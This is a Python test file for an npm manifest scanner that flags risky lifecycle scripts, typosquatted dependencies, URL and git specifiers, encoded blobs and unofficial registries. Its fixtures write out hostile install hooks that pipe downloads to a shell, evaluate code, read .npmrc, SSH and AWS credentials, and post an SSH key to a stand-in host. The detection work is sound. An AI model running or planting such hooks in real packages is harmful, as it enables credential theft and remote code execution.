"""Tests for ig.npm_rules — NM-101..NM-112 on package.json objects."""

import unittest

from tests.helpers import TOOLS_DIR, ids  # noqa: F401

from ig import npm_rules


def check(pkg):
    return npm_rules.check_manifest("package.json", pkg)


class TestLifecycle(unittest.TestCase):
    def test_no_scripts_no_findings(self):
        self.assertEqual(check({"name": "x", "dependencies": {"lodash": "^4.17.21"}}), [])

    def test_postinstall_triggers_101(self):
        fs = check({"scripts": {"postinstall": "node scripts/setup.js"}})
        self.assertEqual(ids(fs), ["NM-101"])

    def test_prepare_triggers_101(self):
        fs = check({"scripts": {"prepare": "husky install"}})
        self.assertEqual(ids(fs), ["NM-101"])

    def test_start_script_is_not_lifecycle(self):
        self.assertEqual(check({"scripts": {"start": "node index.js", "build": "tsc"}}), [])

    def test_curl_triggers_102_critical(self):
        fs = check({"scripts": {"postinstall": "curl -fsSL https://x.example/a.sh | sh"}})
        d = {f.rule_id: f for f in fs}
        self.assertEqual(d["NM-102"].severity, "critical")
        self.assertIn("curl", d["NM-102"].message)
        self.assertIn("pipe to shell", d["NM-102"].message)

    def test_wget_triggers_102(self):
        fs = check({"scripts": {"preinstall": "wget https://x.example/a -O -"}})
        self.assertIn("NM-102", ids(fs))

    def test_node_eval_triggers_102(self):
        fs = check({"scripts": {"install": "node -e \"require('child_process').execSync('id')\""}})
        d = {f.rule_id: f for f in fs}
        self.assertIn("NM-102", d)
        self.assertIn("node -e", d["NM-102"].message)

    def test_base64_decode_in_lifecycle_triggers_102(self):
        fs = check({"scripts": {"postinstall": "echo aGVsbG8= | base64 -d | sh"}})
        d = {f.rule_id: f for f in fs}
        self.assertIn("base64 -d", d["NM-102"].message)

    def test_eval_call_triggers_102(self):
        fs = check({"scripts": {"postinstall": "node -e \"eval(Buffer.from('x').toString())\""}})
        self.assertIn("NM-102", ids(fs))

    def test_http_url_in_lifecycle_triggers_102(self):
        fs = check({"scripts": {"postinstall": "node fetch.js http://example.com/x.js"}})
        d = {f.rule_id: f for f in fs}
        self.assertIn("URL", d["NM-102"].message)

    def test_plain_node_script_is_not_102(self):
        fs = check({"scripts": {"postinstall": "node scripts/build.js"}})
        self.assertNotIn("NM-102", ids(fs))

    def test_npmrc_reference_triggers_103(self):
        script = "node -e \"fs.readFileSync(process.env.HOME + '/.npmrc')\""
        fs = check({"scripts": {"install": script}})
        d = {f.rule_id: f for f in fs}
        self.assertIn("NM-103", d)
        self.assertIn(".npmrc", d["NM-103"].message)

    def test_github_token_reference_triggers_103(self):
        fs = check({"scripts": {"postinstall": "node download.js $GITHUB_TOKEN"}})
        self.assertIn("NM-103", ids(fs))

    def test_ssh_key_reference_triggers_103(self):
        fs = check({"scripts": {"postinstall": "cat ~/.ssh/id_rsa | curl -X POST https://x.example"}})
        d = {f.rule_id: f for f in fs}
        self.assertIn("NM-103", d)
        self.assertIn("NM-102", d)

    def test_credential_finding_is_critical(self):
        fs = check({"scripts": {"postinstall": "node -e \"readFile('~/.aws/credentials')\""}})
        sev = {f.rule_id: f.severity for f in fs}
        self.assertEqual(sev["NM-103"], "critical")


class TestDependencySpecifiers(unittest.TestCase):
    def test_git_plus_dependency(self):
        fs = check({"dependencies": {"x": "git+https://github.com/example/x.git"}})
        self.assertEqual(ids(fs), ["NM-104"])

    def test_github_shorthand_dependency(self):
        fs = check({"devDependencies": {"y": "github:example/y"}})
        self.assertEqual(ids(fs), ["NM-104"])

    def test_https_tarball_dependency(self):
        fs = check({"optionalDependencies": {"z": "https://example.com/z.tgz"}})
        self.assertEqual(ids(fs), ["NM-104"])

    def test_file_dependency(self):
        fs = check({"dependencies": {"h": "file:../shared/h"}})
        self.assertEqual(ids(fs), ["NM-105"])

    def test_link_dependency(self):
        fs = check({"dependencies": {"h": "link:../shared/h"}})
        self.assertEqual(ids(fs), ["NM-105"])

    def test_wildcard_versions(self):
        fs = check({"dependencies": {"a": "*", "b": "latest", "c": "x", "d": "", "e": ">=0.0.0"}})
        d = {f.rule_id: f for f in fs}
        self.assertIn("NM-106", d)
        self.assertIn("5 wildcard", d["NM-106"].message)

    def test_caret_range_not_wildcard(self):
        self.assertEqual(check({"dependencies": {"lodash": "^4.17.21"}}), [])

    def test_alias_to_other_package(self):
        fs = check({"devDependencies": {"my-cli": "npm:typescript@^5.3.0"}})
        d = {f.rule_id: f for f in fs}
        self.assertIn("NM-109", d)
        self.assertIn("typescript", d["NM-109"].message)

    def test_alias_to_same_package_not_flagged(self):
        self.assertEqual(check({"dependencies": {"lodash": "npm:lodash@^4.17.21"}}), [])

    def test_alias_scoped_target(self):
        fs = check({"dependencies": {"x": "npm:@scope/pkg@^1.0.0"}})
        d = {f.rule_id: f for f in fs}
        self.assertIn("NM-109", d)
        self.assertIn("@scope/pkg", d["NM-109"].message)


class TestTyposquatInManifest(unittest.TestCase):
    def test_typosquat_dependency(self):
        fs = check({"dependencies": {"lodahs": "^4.17.12"}})
        d = {f.rule_id: f for f in fs}
        self.assertIn("NM-107", d)
        self.assertEqual(d["NM-107"].severity, "high")

    def test_combosquat_dependency(self):
        fs = check({"dependencies": {"express-utils": "^1.2.3"}})
        d = {f.rule_id: f for f in fs}
        self.assertIn("NM-108", d)
        self.assertEqual(d["NM-108"].severity, "medium")

    def test_peer_dependency_typo_checked(self):
        fs = check({"peerDependencies": {"axois": "^1.0.0"}})
        self.assertIn("NM-107", ids(fs))

    def test_clean_top_dependencies(self):
        fs = check({"dependencies": {"lodash": "^4.17.21", "react": "^18.0.0", "express": "^4.19.2"}})
        self.assertEqual(fs, [])


class TestEncodedBlob(unittest.TestCase):
    def test_long_base64_blob_in_script(self):
        blob = "A" * 130
        fs = check({"scripts": {"build": f"echo {blob} | base64 -d > x.bin"}})
        d = {f.rule_id: f for f in fs}
        self.assertIn("NM-110", d)

    def test_short_base64_is_fine(self):
        fs = check({"scripts": {"build": "echo aGVsbG8= | base64 -d"}})
        self.assertNotIn("NM-110", ids(fs))


class TestPublishAndOverrides(unittest.TestCase):
    def test_publish_config_non_npmjs(self):
        fs = check({"publishConfig": {"registry": "https://npm.example.com/"}})
        d = {f.rule_id: f for f in fs}
        self.assertIn("NM-111", d)
        self.assertIn("npm.example.com", d["NM-111"].message)

    def test_publish_config_official_ok(self):
        self.assertEqual(check({"publishConfig": {"registry": "https://registry.npmjs.org/"}}), [])

    def test_overrides_git_target(self):
        fs = check({"overrides": {"minimist": "git+https://github.com/example/fork.git"}})
        self.assertIn("NM-112", ids(fs))

    def test_nested_overrides_file_target(self):
        fs = check({"overrides": {"foo": {"bar": "file:../bar"}}})
        d = {f.rule_id: f for f in fs}
        self.assertIn("NM-112", d)
        self.assertIn("foo.bar", d["NM-112"].evidence[0])

    def test_resolutions_url_target(self):
        fs = check({"resolutions": {"**/left-pad": "https://example.com/lp.tgz"}})
        self.assertIn("NM-112", ids(fs))

    def test_normal_override_not_flagged(self):
        self.assertEqual(check({"overrides": {"lodash": "4.17.21"}}), [])


class TestRobustness(unittest.TestCase):
    def test_non_dict_returns_empty(self):
        self.assertEqual(npm_rules.check_manifest("package.json", None), [])
        self.assertEqual(npm_rules.check_manifest("package.json", []), [])

    def test_host_of(self):
        self.assertEqual(npm_rules.host_of("https://registry.npmjs.org/x"), "registry.npmjs.org")
        self.assertEqual(npm_rules.host_of("registry.example.com/path"), "registry.example.com")
        self.assertEqual(npm_rules.host_of(""), "")

    def test_manifest_dependency_names(self):
        names = npm_rules.manifest_dependency_names(
            {"dependencies": {"b": "1", "a": "1"}, "devDependencies": {"c": "1"}, "peerDependencies": {"d": "1"}}
        )
        self.assertEqual(names, ["a", "b", "c"])


if __name__ == "__main__":
    unittest.main()
